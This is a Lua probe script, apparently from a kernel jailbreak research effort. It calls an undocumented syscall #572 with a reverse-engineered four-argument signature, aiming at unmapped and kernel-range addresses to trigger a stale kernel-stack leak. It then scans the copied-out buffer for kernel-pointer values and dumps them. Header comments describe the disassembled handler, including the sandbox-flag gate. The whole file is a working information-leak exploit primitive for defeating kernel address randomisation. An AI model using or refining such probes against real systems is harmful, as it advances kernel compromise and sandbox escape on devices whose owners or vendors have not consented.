-- CRASH_CLASS: LOW
-- PROBE p825v2: #572 with the DECODED 4-arg signature
--
-- dive10 law (results/phase24_jail_pfs/sys_572_handler_disasm_14_22_20261203.txt):
--   syscall 572(VA, cmd, outbuf, len)   [syscalls_list narg=4 confirms]
--   - VA  : query address (page-aligned by & ~0x3FFF in-kernel)
--   - cmd : bit0 selects path; bit0=0 → the non-bzero candidate branch
--   - outbuf: user dst of copyout (0x48 max)
--   - len : user_len; copyout length = min(len, 0x48)
--   - the leak filler (0x80cde2f0) runs when VA > 0x7efffffff
--   - gates: vm-map check (VA page <= vm_map extent), proc gate
--     (td->proc->0xc81 = sandbox flag: 0 → cmd unmasked, 1 → cmd&1 only)
--
-- Targets: far-unmapped VAs above 0x7efffffff (reach the filler), plus
-- in-region VAs below (control group). Both cmd=0 and cmd=1 variants.

print("=== PROBE P825v2: #572 4-arg stale-stack leak ===")
print("")

syscall.resolve({ sc_getpid = 20 })

local function to_num(v)
    if type(v) == "table" and v.tonumber then return v:tonumber() end
    return tonumber(v) or 0
end
local function make_syscall(num)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    t.syscall_no = num
    setmetatable(t, getmetatable(syscall.pipe))
    return t
end
local function hexn(v) return string.format("0x%x", to_num(v)) end

local sc_572 = make_syscall(572)
local sc_674 = make_syscall(674)
local sc_getpid = make_syscall(20)
local sc_674 = make_syscall(674)
print("pid = " .. to_num(sc_getpid()))

local LEAKBUF = 0x100
local outbuf = memory.alloc(LEAKBUF)

local TARGETS = {
    { name = "far-above (0x7f000000000)", va = 0x7f000000000 },
    { name = "far-above (0x10000000000)", va = 0x10000000000 },
    { name = "far-above (0x8000000000)",  va = 0x8000000000 },
    { name = "kernel-VA zone (0xffffff8000000000)", va = 0xffffff8000000000 },
    { name = "in-region control (0x1f024000)", va = 0x1f024000 },
}

for gi, tgt in ipairs(TARGETS) do
    print("")
    print("target: " .. tgt.name)
    for _, cmd in ipairs({0, 1}) do
        for off = 0, LEAKBUF - 8, 8 do
            memory.write_qword(outbuf + off, 0)
        end
        local rv = nil
        local ok = pcall(function()
            rv = to_num(sc_572(uint64(tgt.va), uint64(cmd), uint64(outbuf), uint64(0x48)))
        end)
        local nonzero = 0
        local kernelshape = {}
        if ok then
            for off = 0, 0x48, 8 do
                local v = to_num(memory.read_qword(outbuf + off))
                if v ~= 0 then
                    nonzero = nonzero + 1
                    if v >= 0xFFFFFFFF80000000 or (v >= 0x800000000 and v < 0x80000000000) then
                        kernelshape[#kernelshape+1] = hexn(v)
                    end
                end
            end
        end
        print(string.format("  cmd=%d ok=%s rv=%s nonzero=%d %s",
            cmd, tostring(ok), hexn(rv or -1), nonzero,
            (#kernelshape > 0) and ("KERNEL-SHAPE: " .. table.concat(kernelshape, " ")) or ""))
        if nonzero > 0 then
            local dump = {}
            for off = 0, 0x48, 8 do
                dump[#dump+1] = hexn(memory.read_qword(outbuf + off))
            end
            print("    dump: " .. table.concat(dump, " "))
        end
    end
end

print("")
print("=== P825v2 complete ===")
